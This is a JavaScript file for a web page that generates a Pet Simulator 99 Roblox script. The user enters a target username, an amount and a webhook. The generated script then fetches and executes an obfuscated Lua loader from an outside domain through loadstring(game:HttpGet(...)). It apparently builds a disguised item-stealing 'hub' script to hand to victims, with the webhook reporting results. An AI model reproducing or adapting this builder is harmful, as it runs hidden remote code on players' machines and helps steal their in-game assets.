var IMAGE_URL = "https://i.ibb.co/LXj49YB3/image.png";
// MAKE SURE THIS IS YOUR LUAVIFY LINK
var OBFUSCATED_MAIN_SCRIPT = "https://luavify.dpdns.org/files/v4/loaders/89ace295bec7fbc775baeec6c5403a2f.lua";

function generateScript() {
    var targetUser = document.getElementById("username").value.trim();
    var amount = document.getElementById("amount").value;
    var webhook = document.getElementById("webhook").value.trim();
    
    if (targetUser === "") {
        alert("Please enter a username.");
        return;
    }

    var lines = [
        "-- INFINITY - AUTO MOREIRA",
        "getgenv().PS99_Target = '" + targetUser + "'",
        "getgenv().PS99_Amount = '" + amount + "'",
        "getgenv().PS99_Image = '" + IMAGE_URL + "'"
    ];

    if (webhook !== "") {
        lines.push("getgenv().PS99_Webhook = '" + webhook + "'");
    }

    lines.push("", "loadstring(game:HttpGet('" + OBFUSCATED_MAIN_SCRIPT + "'))()");

    // Using String.fromCharCode(10) to ensure newlines work everywhere
    var newline = String.fromCharCode(10);
    document.getElementById("output").value = lines.join(newline);
}

function copyScript() {
    var output = document.getElementById("output");
    if (output.value === "") {
        alert("Please generate the script first.");
        return;
    }
    
    output.select();
    document.execCommand("copy");
    
    var btn = document.querySelector(".copy-btn");
    var originalText = btn.innerText;
    btn.innerText = "Copied!";
    btn.style.background = "#00ffcc";
    btn.style.color = "#000";
    
    setTimeout(function() {
        btn.innerText = originalText;
        btn.style.background = "#fff";
        btn.style.color = "#000";
    }, 2000);
}

function downloadScript() {
    var output = document.getElementById("output");
    if (output.value === "") {
        alert("Please generate the script first.");
        return;
    }
    
    var blob = new Blob([output.value], {type: "text/plain"});
    var url = window.URL.createObjectURL(blob);
    var a = document.createElement("a");
    a.href = url;
    a.download = "infinity_hub_ps99.lua";
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    window.URL.revokeObjectURL(url);
}
